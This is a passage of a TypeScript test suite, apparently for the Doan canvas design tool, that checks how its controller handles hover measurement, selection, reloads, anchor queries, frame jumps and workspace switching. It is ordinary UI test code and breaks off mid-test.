        h.host.dispatchEvent(Object.assign(new Event("pointermove"), { altKey: true }));
        await flush();
        expect(hoverAts(h)).toEqual([]);
        act(h, true);
        await flush();
        expect(hoverAts(h)).toEqual([{ type: "hover-at", x: 300, y: 220, seq: hoverSeq(h) }]);
        hover(h);
        expect(labels(h)).toEqual(["30"]);
      } finally { h.controller.dispose(); }
    });

    it.each<[string, (h: H) => void]>([
      ["the pointer is over app chrome above the canvas", h => { (h.doc as { elementFromPoint?: () => unknown }).elementFromPoint = () => ({}); }],
      ["the pointer is outside the board area", h => { h.cursor.at = { x: 900, y: 300 }; }],
      ["main has no cursor point", h => { h.cursor.at = null; }],
    ])("asks nothing when %s", async (_name, arrange) => {
      const h = harness();
      try {
        overCanvas(h);
        arrange(h);
        h.controller.command("reload");
        h.layout({ document: "doc2" });
        await flush();
        expect(hoverAts(h)).toEqual([]);
      } finally { h.controller.dispose(); }
    });

    // The re-found hover is not the person moving, or an agent's frequent reloads
    // would keep the follow rest and the docked buddy's rest from ever ending.
    it("does not count the re-found hover as the person moving, but the next one", async () => {
      vi.useFakeTimers();
      const h = harness();
      try {
        overCanvas(h);
        vi.setSystemTime(1_000_000);
        h.controller.command("reload");
        h.layout({ document: "doc2" });
        await flush();
        expect(hoverAts(h)).toHaveLength(1);
        const before = h.controller.personMovedAt();
        vi.setSystemTime(1_010_000);
        hover(h);
        expect(h.markOf("hover")?.hidden).toBe(false);
        expect(h.controller.personMovedAt()).toBe(before);
        vi.setSystemTime(1_020_000);
        hover(h, { x: 10, y: 60, width: 60, height: 10 });
        expect(h.controller.personMovedAt()).toBe(1_020_000);
      } finally { h.controller.dispose(); }
    });

    // The cursor is in window px; the board area starts at (50, 40) and the board is at 200 %.
    it("names the canvas point under the cursor through the area's origin and the board's scale", async () => {
      const h = harness();
      try {
        overCanvas(h);
        h.viewport.getBoundingClientRect = () => ({ left: 50, top: 40, right: 850, bottom: 640, x: 50, y: 40, width: 800, height: 600 }) as DOMRect;
        h.controller.zoomTo(2);
        const view = h.controller.currentView();
        h.cursor.at = { x: 450, y: 340 };
        h.controller.command("reload");
        h.layout({ document: "doc2" });
        await flush();
        expect(view.scale).toBe(2);
        expect(hoverAts(h)).toEqual([{ type: "hover-at", x: (450 - 50 - view.x) / 2, y: (340 - 40 - view.y) / 2, seq: hoverSeq(h) }]);
      } finally { h.controller.dispose(); }
    });

    it("asks nothing while a hover is still shown", async () => {
      const h = harness();
      try {
        overCanvas(h);
        h.controller.setCanvasPage(true);
        start(h);
        h.controller.setCovered(true);
        h.controller.setCovered(false);
        await flush();
        expect(hoverAts(h)).toEqual([]);
      } finally { h.controller.dispose(); }
    });
  });

  // Without a measurement, Option keeps hiding the hover: an ⌥-click selects nothing, so a hover would mislead.
  it("with nothing selected, Option hides the hover and measures nothing", () => {
    const h = harness();
    try {
      hover(h);
      h.key("Alt");
      hover(h);
      expect(h.markOf("hover")?.hidden).toBe(true);
      expect(measuring(h)).toBe(false);
    } finally { h.controller.dispose(); }
  });

  // Unlike Figma, this measures: Doan's hover target is the next click's step into the frame.
  it("with a frame selected, measures to the element inside it that the next click would select", () => {
    const h = harness();
    try {
      h.select(1, { target: { ...h.target, rect: { x: 400, y: 440, width: 220, height: 180 } } });
      h.key("Alt");
      hover(h, { x: 440.5, y: 490, width: 80, height: 60 });
      expect(labels(h)).toEqual(["40.5", "50", "70", "99.5"]);
    } finally { h.controller.dispose(); }
  });

  // POSTMORTEM 2026-10-23 'Hover commands discarded pending selection replies'.
  it("Option pressed while a selection reply is pending moves no selection seq", () => {
    const h = harness();
    try {
      h.controller.selectFrame(1, "hero");
      h.key("Alt");
      expect(posted(h).filter(m => m.type === "pick-frame" || m.type === "select-anchor" || m.type === "select-parent" || m.type === "clear").map(m => m.seq)).toEqual([1]);
      h.select(1, { target: { ...h.target, element: undefined } });
      expect(h.state().selection).toMatchObject({ frame: { id: "hero" } });
      hover(h);
      expect(labels(h)).toEqual(["30"]);
    } finally { h.controller.dispose(); }
  });

  it("follows the board through a wheel pan and a pinch from the canvas while Option is held", () => {
    const h = harness();
    try {
      start(h);
      h.receive({ type: "wheel", dx: 0, dy: 40, ctrl: false, meta: false, deltaMode: 0, x: 120, y: 30 });
      expect(labels(h)).toEqual(["30"]);
      expect(lines(h)[0]!.style).toMatchObject({ left: "170px", top: "69px", width: "30px" });
      h.receive({ type: "wheel", dx: 0, dy: -50, ctrl: true, meta: false, deltaMode: 0, x: 120, y: 30 });
      expect(labels(h)).toEqual(["30"]);
      expect(lines(h)[0]!.style.width).not.toBe("30px");
      altUp(h);
      h.receive({ type: "wheel", dx: 0, dy: 40, ctrl: false, meta: false, deltaMode: 0, x: 120, y: 30 });
      expect(h.markOf("hover")?.hidden).toBe(true);
    } finally { h.controller.dispose(); }
  });

  it("marks a touching target as measured, with no lines", () => {
    const h = harness();
    try {
      h.select(1);
      h.key("Alt");
      hover(h, { x: 70, y: 20, width: 40, height: 18 });
      expect(lines(h)).toEqual([]);
      expect(h.markOf("hover")?.hidden).toBe(false);
      expect(outlined(h, "hover")).toBe(true);
      expect(outlined(h, "selected")).toBe(true);
    } finally { h.controller.dispose(); }
  });

  it("redraws the lines with the board on a zoom, keeping canvas px numbers", () => {
    const h = harness();
    try {
      start(h);
      const before = { ...lines(h)[0]!.style };
      h.controller.zoomTo(2);
      expect(labels(h)).toEqual(["30"]);
      expect(lines(h)[0]!.style.width).toBe("60px");
      expect(lines(h)[0]!.style.left).not.toBe(before.left);
    } finally { h.controller.dispose(); }
  });
});

// When the selection clears or stays is pure (selection.test.ts); these pin that the controller applies it.
describe("selection wiring", () => {
  afterEach(() => { vi.useRealTimers(); vi.unstubAllGlobals(); });

  const cleared = (h: ReturnType<typeof selectionHarness>) => {
    expect(h.state()).toMatchObject({ selection: null, notice: "" });
    expect(h.send).toHaveBeenLastCalledWith([]);
    expect(h.markOf("selected")?.hidden).toBe(true);
  };

  it("a reload that never lays out clears the selection after the 5 s timeout", () => {
    vi.useFakeTimers();
    const h = selectionHarness();
    try {
      h.select(1);
      h.controller.command("reload");
      vi.advanceTimersByTime(FIRST_LAYOUT_TIMEOUT_MS - 1);
      expect(h.state().selection).not.toBeNull();
      vi.advanceTimersByTime(1);
      expect(h.state().status).toBe("failed");
      cleared(h);
    } finally { h.controller.dispose(); }
  });

  // A reload of a laid-out canvas keeps the previous layout with a null status; a reload of a failed one loads afresh.
  it("keeps a null status through a reload of the open canvas until its first layout or the timeout", () => {
    vi.useFakeTimers();
    const h = selectionHarness();
    try {
      h.controller.command("reload");
      expect(h.state().status).toBeNull();
      h.layout({ document: "two" });
      expect(h.state().status).toBeNull();
      h.controller.command("reload");
      vi.advanceTimersByTime(FIRST_LAYOUT_TIMEOUT_MS);
      expect(h.state().status).toBe("failed");
      h.controller.command("reload");
      expect(h.state().status).toBe("loading");
    } finally { h.controller.dispose(); }
  });

  it("a document that never answers measure after its load is unlisted and clears the selection", () => {
    vi.useFakeTimers();
    const h = selectionHarness();
    try {
      h.select(1);
      h.current().dispatchEvent(new Event("load"));
      vi.advanceTimersByTime(1000);
      expect(h.state().unlisted).toBe(true);
      cleared(h);
    } finally { h.controller.dispose(); }
  });

  it("a new document resets seq, so its first click is not dropped as stale", () => {
    const h = selectionHarness();
    try {
      h.select(1);
      h.key("Escape");
      h.controller.selectFrame(1, "hero");
      h.layout({ href: h.other.url });
      h.select(1, { href: h.other.url });
      expect(h.state().selection).toMatchObject({ tag: "span" });
    } finally { h.controller.dispose(); }
  });

  it("a transient folder error keeps the selection and its mark", () => {
    const h = selectionHarness();
    try {
      h.select(1);
      h.controller.updateEntries([{ path: "/repo", kind: "error", message: "busy", config: "/repo/.doan/config.json" }]);
      expect(h.state()).toMatchObject({ error: "busy", selection: { tag: "span" } });
      expect(h.markOf("selected")?.hidden).toBe(false);
      expect(h.send).toHaveBeenCalledTimes(1);
    } finally { h.controller.dispose(); }
  });

  it.each<[string, FolderEntry]>([
    ["the canvas is gone from the list", { path: "/repo", kind: "list", servedRev: 0, canvases: [] }],
    ["the project is not found", { path: "/repo", kind: "notFound" }],
    ["the project is not initialized", { path: "/repo", kind: "uninitialized" }],
  ])("clears when %s", (_name, entry) => {
    const h = selectionHarness();
    try {
      h.select(1);
      h.controller.updateEntries([entry]);
      cleared(h);
    } finally { h.controller.dispose(); }
  });

  // PRODUCT §5 item 3 'Problem states': the overlay names the problem, so the cleared canvas adds no sentence.
  it.each(["uninitialized", "notFound"] as const)("clears an open canvas of a %s project without a problem sentence", kind => {
    const h = selectionHarness();
    try {
      h.select(1);
      h.controller.updateEntries([{ path: "/repo", kind }]);
      expect(h.state()).toMatchObject({ open: null, status: "missing", message: "" });
    } finally { h.controller.dispose(); }
  });

  it("clears when the project is closed", () => {
    const h = selectionHarness();
    try {
      h.select(1);
      h.controller.updateEntries([]);
      cleared(h);
    } finally { h.controller.dispose(); }
  });

  it("a hover redraws the mark without re-rendering React", () => {
    const h = selectionHarness();
    try {
      h.changed.mockClear();
      h.receive({ type: "hover", seq: 0, rect: { x: 0, y: 0, width: 4, height: 4 } });
      expect(h.markOf("hover")?.hidden).toBe(false);
      expect(h.changed).not.toHaveBeenCalled();
    } finally { h.controller.dispose(); }
  });

  it("a select measured at another iframe height is kept without its rect until the next layout", () => {
    const h = selectionHarness();
    try {
      h.select(1, { viewport: 900 });
      expect(h.state().selection).toMatchObject({ tag: "span" });
      expect(h.markOf("selected")?.hidden ?? true).toBe(true);
      h.layout({ seq: 1, selectedRects: [h.target.rect] });
      expect(h.markOf("selected")?.hidden).toBe(false);
    } finally { h.controller.dispose(); }
  });

  it("Esc in a text field of the app does not clear", () => {
    const h = selectionHarness();
    try {
      h.select(1);
      const event = new Event("keydown");
      Object.defineProperties(event, { key: { value: "Escape" }, target: { value: { tagName: "INPUT", isContentEditable: false } } });
      h.host.dispatchEvent(event);
      expect(h.state().selection).not.toBeNull();
    } finally { h.controller.dispose(); }
  });
});

describe("selection under a problem overlay", () => {
  afterEach(() => vi.unstubAllGlobals());

  it("keeps the selection on Escape while the canvas is covered", () => {
    const h = selectionHarness();
    try {
      h.select(1);
      h.controller.setCovered(true);
      h.key("Escape");
      expect(h.state().selection).not.toBeNull();
      h.controller.setCovered(false);
      h.key("Escape");
      stepAnswer(h);
      expect(h.state().selection).toBeNull();
    } finally { h.controller.dispose(); }
  });
});

describe("independent pending selection and hover commands", () => {
  afterEach(() => vi.unstubAllGlobals());

  it.each(["frame", "reload", "click"])("keeps a pending %s selection across Alt and leave", (kind) => {
    const h = selectionHarness();
    try {
      let selectionSeq = 1;
      if (kind === "reload") h.select(1);
      if (kind === "frame") h.controller.selectFrame(1, "hero");
      if (kind === "reload") { h.controller.command("reload"); h.layout(); }
      h.receive({ type: "hover", seq: 0, rect: h.target.rect });
      h.host.dispatchEvent(new Event("pointermove"));
      h.key("Alt");
      h.host.dispatchEvent(Object.assign(new Event("keyup"), { key: "Alt" }));
      expect(h.current().contentWindow.postMessage).toHaveBeenLastCalledWith({ type: "hover-alt", alt: false, seq: 3 }, "*");
      h.select(selectionSeq, { target: { ...h.target, tag: "button" } });
      h.layout({ seq: selectionSeq, selectedRects: [h.target.rect] });
      expect(h.state().selection?.tag).toBe("button");
      expect(h.markOf("selected")?.hidden).toBe(false);
    } finally { h.controller.dispose(); }
  });

  it.each(["Escape", "new selection"])("still rejects a delayed selection after %s and hover commands", (action) => {
    const h = selectionHarness();
    try {
      h.select(1);
      h.controller.selectFrame(1, "hero");
      if (action === "Escape") { h.key("Escape"); stepAnswer(h); }
      else h.controller.selectFrame(0, "intro");
      h.key("Alt");
      h.host.dispatchEvent(Object.assign(new Event("keyup"), { key: "Alt" }));
      h.select(2, { target: { ...h.target, tag: "stale" } });
      expect(h.state().selection?.tag).not.toBe("stale");
      if (action === "Escape") expect(h.state().selection).toBeNull();
      else {
        h.select(3, { target: { ...h.target, tag: "fresh" } });
        expect(h.state().selection?.tag).toBe("fresh");
      }
    } finally { h.controller.dispose(); }
  });
});

// location.reload(), href="" or a link to its own file: a new document token at the same href starts both channels at 0.
describe("a canvas replacing its own document at the same URL", () => {
  afterEach(() => vi.unstubAllGlobals());
  // The selection and hover channels; the visible area (text-area) goes to every new document.
  const posted = (h: ReturnType<typeof selectionHarness>) => h.current().contentWindow.postMessage.mock.calls.map(c => c[0] as Record<string, unknown>).filter(m => m.type !== "text-area");
  const altTap = (h: ReturnType<typeof selectionHarness>) => { h.key("Alt"); h.host.dispatchEvent(Object.assign(new Event("keyup"), { key: "Alt" })); };

  it("reanchors the selection from seq 1, and the new document's click selects and its hover shows", () => {
    const h = selectionHarness();
    try {
      h.layout({ document: "doc" });
      h.select(3);
      h.key("Escape");
      altTap(h);
      const before = posted(h).length;
      h.layout({ document: "doc2" });
      expect(posted(h).slice(before).filter(m => m.type === "select-anchor")).toEqual([{ type: "select-anchor", anchors: [{ doanId: "cta", selector: '[data-doan-id="cta"]' }], seq: 1 }]);
      expect(h.markOf("selected")?.hidden).toBe(true);
      // Hover marks wait for the reanchor, as after an app reload.
      h.select(1, { answer: "select-anchor" });
      expect(h.markOf("selected")?.hidden).toBe(false);
      h.receive({ type: "hover", seq: 0, rect: h.target.rect });
      expect(h.markOf("hover")?.hidden).toBe(false);
      h.select(2, { target: { ...h.target, tag: "button" } });
      expect(h.state().selection?.tag).toBe("button");
    } finally { h.controller.dispose(); }
  });

  it("without a selection sends nothing, and the new document's first click selects", () => {
    const h = selectionHarness();
    try {
      h.layout({ document: "doc" });
      h.controller.selectFrame(1, "hero");
      h.key("Escape");
      altTap(h);
      h.receive({ type: "hover", seq: 2, rect: h.target.rect });
      const before = posted(h).length;
      h.layout({ document: "doc2" });
      expect(posted(h).slice(before)).toEqual([]);
      expect(h.markOf("hover")?.hidden).toBe(true);
      h.select(1);
      expect(h.state().selection?.tag).toBe("span");
    } finally { h.controller.dispose(); }
  });

  it("resends a held ⌥ to the new document from hover seq 1", () => {
    const h = selectionHarness();
    try {
      h.layout({ document: "doc" });
      altTap(h);
      h.key("Alt");
      const before = posted(h).length;
      h.layout({ document: "doc2" });
      expect(posted(h).slice(before)).toEqual([{ type: "hover-alt", alt: true, seq: 1 }]);
    } finally { h.controller.dispose(); }
  });
});

it("resets both channels on reload and rejects old-window, href and viewport hover", () => {
  const h = selectionHarness();
  try {
    h.select(8);
    h.receive({ type: "hover", seq: 9, rect: h.target.rect });
    const old = h.current();
    h.controller.command("reload");
    h.layout();
    expect(h.current()).not.toBe(old);
    expect(h.current().contentWindow.postMessage).toHaveBeenLastCalledWith(expect.objectContaining({ type: "select-anchor", seq: 1 }), "*");
    h.key("Alt");
    expect(h.current().contentWindow.postMessage).toHaveBeenLastCalledWith({ type: "hover-alt", alt: true, seq: 1 }, "*");
    h.receive({ type: "key", key: "Alt", alt: false, seq: 1 });
    h.receive({ type: "hover", seq: 99, rect: h.target.rect }, old);
    h.receive({ type: "hover", seq: 99, rect: h.target.rect, href: h.other.url });
    h.receive({ type: "hover", seq: 99, rect: h.target.rect, viewport: 999 });
    expect(h.markOf("hover")?.hidden).toBe(true);
    h.select(1);
    h.receive({ type: "hover", seq: 1, rect: h.target.rect });
    expect(h.state().selection?.tag).toBe("span");
    expect(h.markOf("hover")?.hidden).toBe(false);
  } finally { h.controller.dispose(); }
});

describe("anchors channel", () => {
  const queries = (h: ReturnType<typeof selectionHarness>) => h.current().contentWindow.postMessage.mock.calls.map(c => c[0]).filter(c => c.type === "anchors-query");
  const reply = (q: { generation: number; request: number; targets: { id: string }[] }, over: Record<string, unknown> = {}) => ({ type: "anchors", document: "doc", generation: q.generation, request: q.request, revision: 1, width: 600, selectionSeq: 0, selected: null,
    results: [{ id: q.targets[0]!.id, candidates: { frame: ["n1"] } }], rects: [{ node: "n1", x: 40, y: 3000, width: 200, height: 100 }], ...over });

  it("asks for plain targets only once a document has laid out, and moves without selecting", () => {
    const h = selectionHarness();
    try {
      expect(h.controller.locate({ frame: { id: "hero" } }, vi.fn())).toBe(false);
      expect(queries(h)).toEqual([]);
      h.layout({ document: "doc" });
      h.select(1);
      const selected = h.state().selection;
      const settled = vi.fn();
      expect(h.controller.locate({ frame: { id: "hero" } }, settled)).toBe(true);
      const q = queries(h).at(-1);
      expect(q).toMatchObject({ document: "doc", targets: [{ frame: "hero" }] });
      h.send.mockClear(); h.current().contentWindow.postMessage.mockClear();
      h.receive(reply(q));
      expect(settled).toHaveBeenCalledExactlyOnceWith("shown");
      expect(h.markOf("jump-highlight")?.hidden).toBe(false);
      // Only the moved view's visible area (text-area) reaches the canvas.
      expect(h.current().contentWindow.postMessage.mock.calls.map(call => (call[0] as { type: string }).type).filter(type => type !== "text-area")).toEqual([]);
      expect(h.send).not.toHaveBeenCalled();
      expect(h.state().selection).toEqual(selected);
    } finally { h.controller.dispose(); }
  });

  it("rejects replies for another request, document, page, size or target set, and an older revision", () => {
    const h = selectionHarness();
    try {
      h.layout({ document: "doc" });
      const settled = vi.fn();
      h.controller.locate({ frame: { id: "hero" } }, settled);
      const q = queries(h).at(-1);
      for (const patch of [{ request: q.request - 1 }, { generation: q.generation - 1 }, { document: "old" }, { href: "http://localhost/other" }, { viewport: 149 }, { width: 599 },
        { results: [{ id: "other", candidates: { frame: ["n1"] } }] }, { results: [] }, { revision: 0 }]) h.receive(reply(q, patch));
      expect(settled).not.toHaveBeenCalled();
      h.receive(reply(q));
      expect(settled).toHaveBeenCalledExactlyOnceWith("shown");
    } finally { h.controller.dispose(); }
  });

  it("forgets the query with the document: a reply from the replaced one settles nothing", () => {
    const h = selectionHarness();
    try {
      h.layout({ document: "doc" });
      const settled = vi.fn();
      h.controller.locate({ frame: { id: "hero" } }, settled);
      const q = queries(h).at(-1);
      const old = h.current();
      h.controller.command("reload");
      h.receive(reply(q), old);
      h.layout({ document: "doc2" });
      h.receive(reply(q, { document: "doc2" }));
      expect(settled).not.toHaveBeenCalled();
      h.controller.locate({ frame: { id: "hero" } }, settled);
      const next = queries(h).at(-1);
      expect(next.generation).not.toBe(q.generation);
      h.receive(reply(next, { document: "doc2" }));
      expect(settled).toHaveBeenCalledExactlyOnceWith("shown");
    } finally { h.controller.dispose(); }
  });
});


// POSTMORTEM 2026-10-23 'Draft guards changed existing transition timing':
// opening stays synchronous, so Loading shows within the call.
it("opens another canvas synchronously", () => {
  const h = selectionHarness();
  try {
    h.controller.openCanvas("/repo", h.other);
    expect(h.state().status).toBe("loading");
    expect(h.state().open.canvas).toBe(h.other.path);
  } finally { h.controller.dispose(); }
});

// POSTMORTEM 2026-10-23 'Draft guards changed existing transition timing':
// opening, selecting, reloading and following a move all happen within the call.
describe("canvas open, select, reload and move without a draft guard", () => {
  afterEach(() => vi.unstubAllGlobals());

  it("publishes the opened canvas before telling `opened`, then selects and clears within each event", () => {
    const h = selectionHarness();
    try {
      const order: string[] = [];
      h.changed.mockImplementation(state => order.push(`changed:${state.open?.canvas}:${state.status}`));
      h.controller.openCanvas("/repo", h.other, undefined, { opened: () => order.push("opened") });
      expect(order).toEqual([`changed:${h.other.path}:loading`, "opened"]);
      h.layout({ href: h.other.url });
      h.send.mockClear();
      h.select(1, { href: h.other.url });
      expect(h.state().selection?.element).toEqual(h.target.element);
      expect(h.send).toHaveBeenCalledExactlyOnceWith([expect.objectContaining({ canvas: { path: h.other.path, id: "b" } })]);
      h.current().contentWindow.postMessage.mockClear();
      h.key("Escape");
      expect(h.current().contentWindow.postMessage).toHaveBeenCalledWith({ type: "select-parent", seq: 2 }, "*");
      stepAnswer(h, { href: h.other.url });
      expect(h.state().selection).toBeNull();
      expect(h.send).toHaveBeenLastCalledWith([]);
    } finally { h.controller.dispose(); }
  });

  it("follows a moved canvas within the folder update and asks the new document for the selection", () => {
    const h = selectionHarness();
    try {
      const moved = { ...h.row, path: ".doan/canvases/flows/a.html", url: "http://localhost/t/k/f/.doan/canvases/flows/a.html" };
      const followed = vi.fn(() => expect(h.state().open?.canvas).toBe(moved.path));
      h.controller.canvasMoved = followed;
      h.select(1);
      h.controller.updateEntries([{ path: "/repo", kind: "list", servedRev: 0, canvases: [moved, h.other] }]);
      expect(followed).toHaveBeenCalledExactlyOnceWith({ folder: "/repo", from: h.row.path, row: moved });
      expect(h.state()).toMatchObject({ open: { canvas: moved.path } });
      h.layout({ href: moved.url });
      expect(h.current().contentWindow.postMessage).toHaveBeenCalledWith({ type: "select-anchor", seq: 1, anchors: [{ doanId: "cta", selector: '[data-doan-id="cta"]' }] }, "*");
    } finally { h.controller.dispose(); }
  });
});

it("switches workspaces and restores the previous canvas view", () => {
  const { controller, row, changed, board } = loadedController();
  try {
    const other = { ...row, url: "http://localhost/other.html" };
    controller.updateEntries([
      { path: "/repo", kind: "list", servedRev: 0, canvases: [row] },
      { path: "/other", kind: "list", servedRev: 0, canvases: [other] },
    ]);
    controller.command("actualSize");
    controller.wheel({ dx: 20, dy: 30, ctrl: false, meta: false, deltaMode: 0 }, { x: 0, y: 0 });
    const before = board.style.transform;
    const entered = vi.fn();
    controller.openWorkspace("/other", entered);
    expect(entered).toHaveBeenCalledWith("/other");
    expect(changed.mock.lastCall?.[0].open).toBeNull();
    controller.openWorkspace("/repo", entered);
    expect(changed.mock.lastCall?.[0].open?.folder).toBe("/repo");
    expect(board.style.transform).toEqual(before);
  } finally { controller.dispose(); }
});

it("opens a workspace whose project is still being read once the read lists it", () => {
  const { controller, row, changed } = loadedController();
  try {
    const repo: FolderEntry = { path: "/repo", kind: "list", servedRev: 0, canvases: [row] };
    controller.updateEntries([repo, { path: "/added", kind: "loading" }]);
    const entered = vi.fn();
    controller.openWorkspace("/added", entered);
    expect(entered).not.toHaveBeenCalled();
    expect(changed.mock.lastCall?.[0].open?.folder).toBe("/repo");
    controller.updateEntries([repo, { path: "/added", kind: "list", servedRev: 0, canvases: [] }]);
    expect(entered).toHaveBeenCalledExactlyOnceWith("/added");
    expect(changed.mock.lastCall?.[0].open).toBeNull();
    controller.updateEntries([repo, { path: "/added", kind: "list", servedRev: 1, canvases: [] }]);
    expect(entered).toHaveBeenCalledOnce();
  } finally { controller.dispose(); }
});

it("drops a waiting workspace open when a later navigation, a failed read or leaving the workspace supersedes it", () => {
  const { controller, row } = loadedController();
  try {
    const repo: FolderEntry = { path: "/repo", kind: "list", servedRev: 0, canvases: [row] };
    const listed: FolderEntry = { path: "/added", kind: "list", servedRev: 0, canvases: [] };
    const entered = vi.fn();
    const supersede = [
      () => controller.openCanvas("/repo", { ...row, path: ".doan/canvases/b.html", url: "http://localhost/b.html" }),
      () => controller.updateEntries([repo, { path: "/added", kind: "error", message: "bad config", config: "/added/.doan/config.json" }]),
      () => controller.setWorkspaceActive(false),
    ];
    for (const later of supersede) {
      controller.updateEntries([repo, { path: "/added", kind: "loading" }]);
      controller.openWorkspace("/added", entered);
      later();
      controller.updateEntries([repo, listed]);
      controller.setWorkspaceActive(true);
    }
    expect(entered).not.toHaveBeenCalled();
  } finally { controller.dispose(); }
});


describe("Fit and frame jumps inside FIT_INSET", () => {
  const size = { width: 800, height: 600 };
  const tall = (height: number) => [{ id: "tall", x: 0, y: 0, width: 10, height }];

  it("fits a freshly opened canvas below the header's height", () => {
    const h = selectionHarness();
    try {
      expect(h.controller.currentView()).toEqual(fitWidth(600, size, FIT_INSET));
      expect(h.controller.currentView().y).toBe(80);
    } finally { h.controller.dispose(); }
  });

  it("the Fit command returns to the same view after a pan", () => {
    const h = selectionHarness();
    try {
      h.controller.wheel({ dx: 40, dy: 90, ctrl: false, meta: false, deltaMode: 0 }, { x: 200, y: 100 });
      h.controller.command("fit");
      expect(h.controller.currentView()).toEqual(fitWidth(600, size, FIT_INSET));
    } finally { h.controller.dispose(); }
  });

  // A frame taller than the safe height (480) but under 536 would sit under the 56px header band if centred.
  it("a jump to a frame in the tall band puts its top edge 56px down", () => {
    const h = selectionHarness();
    try {
      h.layout({ frames: tall(500) });
      h.controller.jump(0);
      h.layout({ frames: tall(500) });
      expect(h.controller.currentView()).toEqual(fitFrame({ x: 0, y: 0, width: 10, height: 500 }, size, FIT_INSET, { x: 0, y: 0, scale: 1 }));
      expect(h.controller.currentView().y).toBe(80);
    } finally { h.controller.dispose(); }
  });

  it("a jump to a frame that fits the safe area centres it between the header and the toolbar", () => {
    const h = selectionHarness();
    try {
      h.layout({ frames: tall(100) });
      h.controller.jump(0);
      h.layout({ frames: tall(100) });
      // Safe area y 80..520: its centre is 300, the frame's 50px.
      expect(h.controller.currentView().y).toBe(250);
    } finally { h.controller.dispose(); }
  });

  it("the drawer's selectFrame jump uses the same inset", () => {
    const h = selectionHarness();
    try {
      h.layout({ frames: tall(2000) });
      h.controller.selectFrame(0, "tall");
      h.layout({ frames: tall(2000) });
      expect(h.controller.currentView().y).toBe(80);
    } finally { h.controller.dispose(); }
  });
});

describe("frame navigation", () => {
  it("jumps without a selection command or main selection update", () => {
    const h = selectionHarness();
    try {
      h.select(1);
      const selected = h.state().selection;
      h.send.mockClear();
      h.current().contentWindow.postMessage.mockClear();
      h.controller.jump(0);
      expect(h.current().contentWindow.postMessage.mock.calls.map(call => call[0])).toEqual([{ type: "measure" }]);
      h.layout();
      expect(h.state().selection).toEqual(selected);
      expect(h.state().currentFrame).toBe(0);
      expect(h.send).not.toHaveBeenCalled();
      expect(h.markOf("jump-highlight")?.hidden).toBe(false);
    } finally { h.controller.dispose(); }
  });

  it("keeps the same canvas and selection when it is opened again", () => {
    const h = selectionHarness();
    try {
      h.select(1);
      h.controller.openCanvas("/repo", h.row);
      expect(h.frames).toHaveLength(1);
      expect(h.state().selection?.tag).toBe("span");
    } finally { h.controller.dispose(); }
  });

  it("holds the jump mark for 1.2 seconds and removes it on disposal", () => {
    vi.useFakeTimers();
    const h = selectionHarness();
    try {
      h.controller.jump(0);
      h.layout();
      expect(h.markOf("jump-highlight")?.hidden).toBe(false);
      vi.advanceTimersByTime(1199);
      expect(h.markOf("jump-highlight")?.hidden).toBe(false);
      vi.advanceTimersByTime(1);
      expect(h.markOf("jump-highlight")?.hidden).toBe(true);
      h.controller.jump(1); h.layout();
      h.controller.dispose();
      expect(h.overlay.append.mock.calls.at(-1)?.[0].hidden).toBe(true);
    } finally { h.controller.dispose(); vi.useRealTimers(); }
  });
});


it("sends Select to the canvas at once and the selection to main only after its acknowledgement", () => {
  const h = selectionHarness();
  try {
    h.current().contentWindow.postMessage.mockClear();
    h.send.mockClear();
    h.controller.selectFrame(0, "intro");
    expect(h.current().contentWindow.postMessage.mock.calls.map(call => call[0])).toContainEqual({ type: "pick-frame", seq: 1, index: 0, id: "intro" });
    expect(h.send).not.toHaveBeenCalled();
    h.select(1, { target: { ...h.target, element: undefined, frame: { id: "intro" }, frameIndex: 0 } });
    expect(h.send).toHaveBeenCalledWith([expect.objectContaining({ frame: { id: "intro" } })]);
  } finally { h.controller.dispose(); }
});

it("opens a static frame by its first rendered id match without selecting it", () => {
  const h = selectionHarness();
  try {
    h.controller.openCanvas("/repo", h.other, { frame: "dup" });
    h.layout({ href: h.other.url, frames: [
      { id: "different", x: 0, y: 0, width: 100, height: 100 },
      { id: "dup", x: 0, y: 1000, width: 100, height: 100 },
      { id: "dup", x: 0, y: 2000, width: 100, height: 100 },
    ] });
    expect(h.state().currentFrame).toBe(1);
    expect(h.state().selection).toBeNull();
    expect(h.current().contentWindow.postMessage.mock.calls.some(([message]) => message.type === "pick-frame")).toBe(false);
  } finally { h.controller.dispose(); }
});


it.each(["dup", ""])("opens the clicked static index when its id is %j", id => {
  const h = selectionHarness();
  try {
    const found = vi.fn();
    h.controller.openCanvas("/repo", h.other, { frame: id }, { index: 1, found });
    h.layout({ href: h.other.url, frames: [
      { id, x: 0, y: 0, width: 100, height: 100 },
      { id, x: 0, y: 1000, width: 100, height: 100 },
    ] });
    expect(h.state().currentFrame).toBe(1);
    expect(found).toHaveBeenCalledExactlyOnceWith(true);
  } finally { h.controller.dispose(); }
});

it("reports a missing rendered frame and falls back to the first id match after reordering", () => {
  const h = selectionHarness();
  try {
    const found = vi.fn();
    h.controller.openCanvas("/repo", h.other, { frame: "hero" }, { index: 0, found });
    h.layout({ href: h.other.url });
    expect(h.state().currentFrame).toBe(1);
    expect(found).toHaveBeenCalledExactlyOnceWith(true);
    const missing = vi.fn();
    h.controller.openCanvas("/repo", h.other, { frame: "absent" }, { found: missing });
    expect(missing).toHaveBeenCalledExactlyOnceWith(false);
  } finally { h.controller.dispose(); }
});

describe("explicit frame opens before the iframe has a viewport", () => {
  const frames = ["current", "proposed", "last"].map((id, index) => ({ id, x: 48, y: 159 + index * 188, width: 704, height: 188 }));
  const unmeasured = frames.map(({ id }) => ({ id, x: 0, y: 0, width: 0, height: 0 }));

  it.each([false, true])("fits the requested frame from its measured rect (reload %s)", reload => {
    const h = selectionHarness();
    try {
      const found = vi.fn();
      h.controller.openCanvas("/repo", h.other, { frame: "proposed" }, { found });
      h.layout({ href: h.other.url, frames: unmeasured, viewport: 0, height: 0 });
      if (reload) h.controller.command("reload");
      h.layout({ href: h.other.url, frames, height: 987 });
      expect(h.state().currentFrame).toBe(1);
      expect(found).toHaveBeenCalledExactlyOnceWith(true);
    } finally { h.controller.dispose(); }
  });

  it("keeps a request made on an already open, unmeasured canvas through a reload", () => {
    const h = selectionHarness();
    try {
      h.controller.openCanvas("/repo", h.other);
      h.layout({ href: h.other.url, frames: unmeasured, viewport: 0, height: 0 });
      h.controller.openCanvas("/repo", h.other, { frame: "proposed" });
      h.layout({ href: h.other.url, frames: unmeasured, viewport: 0, height: 0 });
      h.controller.command("reload");
      h.layout({ href: h.other.url, frames, height: 987 });
      expect(h.state().currentFrame).toBe(1);
    } finally { h.controller.dispose(); }
  });

  it.each(["last", "absent"])("honours a newer request for %s during remeasurement", id => {
    const h = selectionHarness();
